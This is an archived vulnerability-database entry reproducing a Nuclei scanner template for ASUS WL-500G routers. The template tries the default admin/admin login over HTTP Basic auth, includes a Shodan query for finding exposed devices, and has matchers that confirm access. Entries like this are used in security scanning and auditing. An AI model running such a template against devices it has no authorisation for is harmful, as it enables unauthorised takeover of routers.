---
title: 'asus-wl500g-default-login: ASUS WL-500G - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ASUS WL 500G
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/asus/asus-wl500g-default-login.yaml
biupoc_url: https://poc.biu.life/ti/jTwmSlWic9JF9dmuUpbm-rtNJwdKKpijiCWPFMpzwB0dC10kckKXnMHEEhLEHVZPutw2BshH2QCw0N9v2RzUKP5NOqurq54
references:
- https://router-network.com/asus/wl-500g
- https://modemly.com/Asus-WL-500g-router-setup
- https://deconf.com/default-username-and-password-for-asus-router/
- https://wiki.dd-wrt.com/wiki/index.php/Asus_WL500--_old_descriptions
- https://default-password.info/asus/wl500g
- https://wl500g.info/showthread.php?15467-How-to-reset-password-settings
- https://www.asus.com/us/support/faq/1005263/
- https://router-network.com/asus/wl-500gp-v2
---

# asus-wl500g-default-login: ASUS WL-500G - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jTwmSlWic9JF9dmuUpbm-rtNJwdKKpijiCWPFMpzwB0dC10kckKXnMHEEhLEHVZPutw2BshH2QCw0N9v2RzUKP5NOqurq54) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ASUS WL 500G
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ASUS WL-500 contains a default login vulnerability. Default admin login password 'admin' was found.

## PoC

```yaml
id: asus-wl500g-default-login

info:
  name: ASUS WL-500G - Default Login
  author: ritikchaddha
  severity: high
  description: |
    ASUS WL-500 contains a default login vulnerability. Default admin login password 'admin' was found.
  metadata:
    verified: true
    max-request: 1
    shodan-query: "WL-500G"
  tags: default-login,asus,wl-500,vuln

http:
  - raw:
      - |
        GET /index.asp HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '401 Unauthorized'
        negative: true

      - type: word
        part: body
        words:
          - '"Main_Index_AccessPoint.asp'
          - 'Main_List.asp'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a14ea566c0a2f9ec370a51ed9f6f75f2b0d05535ea0abeafd7b14313f14f03c1022100bf0be7a582d48d06ccbd3b23bdd599db893c5b20ddc9642a97b218b0b87c6641:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_asus-wl500g-default-login-asus-wl-500g-default-login.yaml`](../../pocs/2025/2025_asus-wl500g-default-login-asus-wl-500g-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/asus/asus-wl500g-default-login.yaml
- https://router-network.com/asus/wl-500g
- https://modemly.com/Asus-WL-500g-router-setup
- https://deconf.com/default-username-and-password-for-asus-router/
- https://wiki.dd-wrt.com/wiki/index.php/Asus_WL500--_old_descriptions
- https://default-password.info/asus/wl500g
- https://wl500g.info/showthread.php?15467-How-to-reset-password-settings
- https://www.asus.com/us/support/faq/1005263/
- https://router-network.com/asus/wl-500gp-v2
